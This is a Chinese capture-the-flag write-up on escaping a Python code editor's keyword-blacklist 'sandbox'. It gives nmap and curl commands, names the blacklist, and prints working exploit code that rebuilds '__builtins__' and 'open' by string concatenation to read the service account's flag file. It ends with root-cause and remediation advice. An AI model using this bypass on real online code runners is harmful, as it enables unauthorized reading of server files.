# 一行不差 题解

本题从初始靶机开始，目标是调查公开的 Python Code Editor，确认代码执行限制是否构成真正的安全隔离，并取得编辑器服务账户的 User Flag。

## 端口扫描与服务识别

启动靶机后，在攻击沙箱中设置本次实例的私网 IP，并扫描 TCP 端口：

~~~bash
$ read -r -p 'Target IP: ' TARGET_IP
$ nmap -sC -sV -p- "$TARGET_IP"
~~~

当前镜像对外提供的服务：

~~~text
22/tcp    open  ssh
5000/tcp  open  http
~~~

先访问 Python Code Editor：

~~~bash
$ curl -i "http://$TARGET_IP:5000/"
$ curl -i "http://$TARGET_IP:5000/about"
~~~

首页提供在线 Python 编辑器。点击 Run 后，浏览器将代码以表单方式 POST 到 /run_code，服务器返回 JSON，其中 output 字段包含执行结果。本题不需要先注册账户；公开编辑器即可运行代码。

## 确认代码执行与关键字过滤

先提交一段普通 Python 代码，确认编辑器会执行代码并返回标准输出：

~~~bash
$ curl -sS -X POST \
  --data-urlencode 'code=print(2+3)' \
  "http://$TARGET_IP:5000/run_code" | jq -r '.output'
5
~~~

再提交一个包含受限关键字的例子：

~~~bash
$ curl -sS -X POST \
  --data-urlencode 'code=import os' \
  "http://$TARGET_IP:5000/run_code" | jq -r '.output'
Use of restricted keywords is not allowed.
~~~

应用并没有建立独立的 Python Sandbox。它先对用户提交的源代码进行字符串黑名单检查，再通过 Python exec 执行代码。当前黑名单包含 import、open、os、subprocess、system、eval、exec 和 __builtins__ 等字符串。过滤的是提交文本，不是 Python 最终访问的对象或函数。

## 绕过过滤并读取 User Flag

Python 的 globals() 可以返回当前执行模块的全局命名空间。当前 Flask 应用使用应用模块的 globals() 作为 exec 的全局字典，因此其中保留了 Python 内建对象。黑名单只匹配完整字符串；把受限名称拆开后在运行时拼接，就不会在源代码检查阶段形成连续的禁用词。

在攻击沙箱中创建待执行的 Python 源码：

~~~bash
$ cat > /tmp/code-user.py <<'PY'
b = globals()['__buil' + 'tins__']
reader = (
    b['op' + 'en']
    if isinstance(b, dict)
    else getattr(b, 'op' + 'en')
)
print(reader('/home/app-production/user.txt').read().strip())
PY
~~~

将文件内容作为 code 表单字段提交给编辑器：

~~~bash
$ curl -sS -X POST \
  --data-urlencode code@/tmp/code-user.py \
  "http://$TARGET_IP:5000/run_code" | jq -r '.output'
TTP{...}
~~~

TTP{...} 是占位符。实际响应返回当前实例的完整 User Flag，提交该值即可完成本题。

这里没有建立反向 Shell，也没有在攻击沙箱读取本地文件。open 是在目标 Flask 进程的 Python 执行上下文中取得并调用的，因此读取权限来自运行编辑器的 app-production 服务账户。当前 Flag 文件为 /home/app-production/user.txt，服务进程对该文件具有读取权限。

## 根因与修复

当前实现使用字符串黑名单判断源代码是否包含若干敏感词，再把通过检查的内容交给 Python exec。字符串拼接可以在运行时重新构造被过滤的属性名称；同时，执行环境仍暴露 Flask 应用模块的全局对象和 Python 内建对象。这不是安全的代码沙箱。

生产环境不应在 Web Worker 中直接执行不可信代码。应将执行任务放到独立、短生命周期的隔离进程或容器中，使用独立身份、只读文件系统、资源限制和系统调用限制；不能依赖关键词过滤作为权限边界。

## 参考资料

- dua2z3rr，**Code Walkthrough - HTB Easy | Python Jail Bypass & Backup Script Path Traversal**（2025-08-05 发布，2026-09-01 更新）：https://dua2z3rr.github.io/posts/Code-Walkthrough/
- 0xdf，**HTB: Code**（2025-08-02）：https://0xdf.gitlab.io/2025/08/02/htb-code.html
- [Backy 上游源码](https://github.com/vdbsh/backy)，当前靶机固定版本为 1.2。
